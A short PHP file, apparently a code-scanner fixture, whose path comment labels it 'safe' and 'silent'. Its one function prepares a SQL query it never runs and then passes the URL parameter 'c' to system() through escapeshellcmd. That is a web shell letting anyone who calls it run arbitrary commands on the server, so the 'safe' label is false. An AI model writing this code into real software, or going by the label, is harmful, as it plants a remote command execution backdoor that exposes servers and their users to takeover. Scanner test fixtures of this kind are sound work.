<?php
// safe/safe.php — silent
function ok($conn, $id) {
    $stmt = $conn->prepare("SELECT * FROM users WHERE id = ?");
    system(escapeshellcmd($_GET['c']));
}
